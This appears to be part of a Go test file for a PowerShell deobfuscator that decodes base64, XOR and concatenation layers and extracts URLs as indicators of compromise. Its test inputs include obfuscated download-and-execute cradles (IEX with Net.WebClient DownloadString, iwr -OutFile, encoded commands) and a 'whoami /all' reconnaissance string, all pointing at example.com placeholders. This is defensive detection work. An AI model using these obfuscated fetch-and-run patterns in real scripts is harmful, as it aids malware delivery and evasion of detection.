		list = append(list, strconv.Itoa(int(key3[i])))
	}
	const dec = `function dec($s){-join($s.ToCharArray()|%{[char]([int]$_ -bxor 3)})}; `
	r := Run(dec+`iex (dec ([Text.Encoding]::ASCII.GetString([byte[]](`+strings.Join(list, ",")+`))))`, Options{})
	if len(r.Layers) != 2 || last(r) != payload || r.Layers[1].Technique != "byte-array (xor 0x03)" || len(r.IOCs) != 1 {
		t.Errorf("layers %s, %+v", layersOf(r), r.IOCs)
	}
	// A list in pieces is not read as the longest of them.
	r = Run(`$k=[char]65+'bc';$c=('iex (-join[char[]](36,113,61,39,104,116,116,112,58,47,47,101,120,97,'+'109,112,108,101,46,99,111,109,47,50,39,59,87,114,105,116,101,45,72,111,115,116,32,36,113))')`, Options{})
	if !hasIOC(r, "url", "http://example.com/2") || len(r.IOCs) != 1 || len(r.Layers) != 2 {
		t.Errorf("layers %s, %+v", layersOf(r), r.IOCs)
	}
	r = Run(`iex 'ls' # powershell -enc `+encoded(plain), Options{})
	if !hasIOC(r, "url", "http://example.com/a") {
		t.Errorf("layers %s, %+v", layersOf(r), r.IOCs)
	}
	// No decoder knows the key of base64. Nothing false comes out.
	r = Run(dec+`iex (dec (`+text(string(key3))+`))`, Options{})
	if len(r.Layers) != 1 || len(r.IOCs) != 0 {
		t.Errorf("layers %s, %+v", layersOf(r), r.IOCs)
	}
	// Nor from the bytes of what has been worked out.
	r = Run(`foo (-join([Convert]::FromBase64String('`+base64.StdEncoding.EncodeToString(key3)+`')|%{[char]($_ -bxor 3)}))`, Options{})
	if len(r.Layers) != 1 || !hasIOC(r, "url", "http://p.example.com/x") {
		t.Errorf("layers %s, %+v", layersOf(r), r.IOCs)
	}
	// A character that a number stands for makes no text of bytes.
	if r := Run(`foo ('it'+[char]39+'s a long story')`, Options{}); len(r.Layers) != 1 {
		t.Errorf("layers %s", layersOf(r))
	}
}

// TestRunEveryPayload: the payload that is read first does not hide those that
// other decoders read in the same script.
func TestRunEveryPayload(t *testing.T) {
	const a, b, c = "iwr http://a.example.com/a", "iwr http://b.example.com/b", "iwr http://c.example.com/c"
	b64 := base64.StdEncoding.EncodeToString
	variable := `$z='` + b64([]byte(a)) + `';try{iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($z)))}catch{};`
	literal := `try{iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + b64([]byte(c)) + `')))}catch{};`
	list := `function f{iex(-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}`
	for src, want := range map[string][]string{
		variable + list:           {a, b},
		literal + list:            {b, c},
		variable + literal + list: {c, a, b},
		`try{foo -enc ` + utf16Base64(a) + `}catch{};` + list:                                                     {a, b},
		`$x='http://d.exam'+'ple.com/d';foo $x;` + variable + list:                                                {a, b, "http://d.example.com/d"},
		variable + `function f{iex(-join((` + numbers(a, 7) + `)|%{[char]($_ -bxor 7)}))}`:                        {a}, // twice the same
		variable + `function f{iex(-join((` + numbers("whoami /all", 7) + `)|%{[char]($_ -bxor 7)}))}`:            {a, "whoami /all"},
		variable + `function f{iex(-join((` + numbers(`iex 'iwr http://b.example.com/b'`, 0) + `)|%{[char]$_}))}`: {a, b},
	} {
		r := Run(src, Options{})
		var outputs []string
		for _, l := range r.Layers {
			if slices.Contains(outputs, l.Output) {
				t.Errorf("Run(%q) has a layer twice\n%s", src, layersOf(r))
			}
			outputs = append(outputs, l.Output)
		}
		for _, w := range want {
			if !strings.Contains(strings.Join(outputs, "\n"), w) {
				t.Errorf("Run(%q)\n%s\nlacks %q", src, layersOf(r), w)
			}
		}
		if want[0] == a && last(r) != a {
			t.Errorf("Run(%q)\n%s\ndoes not end in %q", src, layersOf(r), a)
		}
		if r = Run(src, Options{MaxDepth: 1}); len(r.Layers) != 1 {
			t.Errorf("Run(%q) with MaxDepth 1\n%s", src, layersOf(r))
		}
		for _, l := range Run(src, Options{MaxOutput: 20}).Layers {
			if len(l.Output) > 20 {
				t.Errorf("Run(%q) goes over MaxOutput with %q", src, l.Output)
			}
		}
	}
}

// TestRunOneString: what else a script puts together is not lost when all that
// it puts out is one decoded string.
func TestRunOneString(t *testing.T) {
	decode := func(s string) string {
		return `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + base64.StdEncoding.EncodeToString([]byte(s)) + `'))`
	}
	for src, want := range map[string][]string{
		`$u='http://exam'+'ple.com/p';` + decode("Write-Host hi"):                  {"http://example.com/p"},
		`$u='http://exam'+'ple.com/p';` + decode("iwr http://a.example.com/a"):     {"http://example.com/p", "http://a.example.com/a"},
		`$u=` + decode("iwr http://b.example.com/b") + `;` + decode("whoami /all"): {"http://b.example.com/b"},
		`$u=` + decode("whoami /all") + `;` + decode("iwr http://b.example.com/b"): {"http://b.example.com/b"},
		decode("iwr http://a.example.com/a"):                                       {"http://a.example.com/a"},
	} {
		r := Run(src, Options{})
		for _, url := range want {
			if !hasIOC(r, "url", url) {
				t.Errorf("Run(%q)\n%s\n%+v lacks %s", src, layersOf(r), r.IOCs, url)
			}
		}
		if len(r.IOCs) != len(want) {
			t.Errorf("Run(%q)\n%s\n%+v, want only %q", src, layersOf(r), r.IOCs, want)
		}
	}
	const other = "iwr http://b.example.com/b"
	src := `$u=-join((` + numbers(other, 7) + `)|%{[char]($_ -bxor 7)});` + decode("whoami /all")
	if r := Run(src, Options{}); last(r) != "whoami /all" || !strings.Contains(layersOf(r), other) {
		t.Errorf("Run(%q)\n%s\nlacks %q", src, layersOf(r), other)
	}
}

// TestRunMakesNothingUp: what the evaluator leaves as it is, because PowerShell
// does something else with it than it seems, or because it is no code, stays so.
func TestRunMakesNothingUp(t *testing.T) {
	for _, src := range []string{
		// [char] + a number is a number, and what makes a command of two words
		// is no expression.
		`$k = [char]65 + 1; $s = 'http://example.com/' + $k; iwr $s`,
		`$d = Get-Date; $k = [char]65 + 1; $s = 'http://example.com/' + $k; iwr $s`,
		`$a = [char]72 + 1; iex "Write-Host $a"`, `iex ("{0}" -f ([char]72 + 1))`, `foo([char]65+1)`, `$i=5; while($i -gt 0){ $o += [char]65 + 1 }`,
		`iex "who" + "ami"`, `Write-Output 'Copy' + 'right'`,
		// The other operators bind first.
		`'{0}-{1}-x' -f $env:u,'b'+'c'`, `$env:x -f 'a'+'b'`, `$x,'a'+'b'`, `$x*'2'+'3'`, `$x -replace 'a','b'+'c'`,
		`$fmt = Get-Content f.txt; $s = $fmt -f 'http://example.com/'+'x.ps1'`,
		`[int][char]72`, `if($q){[int][char]72 + $x}`, `[char]65 -eq $x`, `foo ([char]72 -as [int])`,
		// Comments, strings, and code in other languages.
		`"use [char]65 for A"`, `$s = "use [char]65 for A"`, `Write-Host 'use [char]39 for a quote'`, `"it's 'a'+'b' here"`, "# the 'a'+'b' trick\nGet-Date",
		"$h = @'\n'a'+'b'\n[char]65\n'@\nSet-Content x.ps1 $h", `$q = "SELECT '" + $id + "' FROM 'a'+'b'"`, `SELECT 'a' + 'b' FROM t WHERE ip = '192.0.2.4'`,
		// What administrators write.
		`Write-Host "Total: " + "x"`, `$sep = [char]9`, `$e = [char]27; Write-Host "$e[31mred$e[0m"`, `$ok = [char]0x2713; Write-Host "$ok done" -ForegroundColor Green`,
		`switch ($c) { ([char]10) { 'nl' } }`, `foreach ($f in $l) { $r = $f,'a'+'b','c' }`,
	} {
		r := Run(src, Options{})
		if len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
		for _, i := range r.IOCs {
			if !strings.Contains(src, i.Value) {
				t.Errorf("Run(%q) made up %s", src, i.Value)
			}
		}
	}
}

// TestRunCutOff: a line that a log cut off shows what is left of it, wherever
// the cut is.
func TestRunCutOff(t *testing.T) {
	for _, src := range []string{
		`iex ('IEX (New-Object Net.WebClient).Downlo'+'adString(''http://exam'+'ple.com/x'')'+'')`,
		`iex(('IWR ht' + 'tp://exam' + 'ple.com/x' + ' -UseB' + 'asicParsing'))`,
		`powershell -nop -c "iex ('iwr http://exam'+'ple.com/x'+' -OutFile y;'+'ls'+'dir')"`,
		`if($q){iwr ('http://exam'+'ple.com/x') -OutFile ('a'+'b.ps1')}`,
	} {
		for end := strings.Index(src, "ple.com/x'") + len("ple.com/x'"); end <= len(src); end++ {
			cut := src[:end]
			if strings.Count(cut, "'")%2 != 0 || strings.HasSuffix(strings.TrimSpace(cut), "+") {
				continue // in a string, or in front of one that is missing
			}
			if r := Run(cut, Options{}); !hasIOC(r, "url", "http://example.com/x") {
				t.Errorf("Run(%q)\n%s\n%+v", cut, layersOf(r), r.IOCs)
			}
		}
	}
	for _, src := range []string{
		`$x = 'a' +`, "foo $i++", "foo # c++ +",
		// What is missing is part of the value.
		`iwr ('http://eX.com/a' -replace 'X','xa'+`, `iex ("{1}{0}"-f 'xy',('z'+`, `iex ('hXXp'+'://a'+`,
	} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}
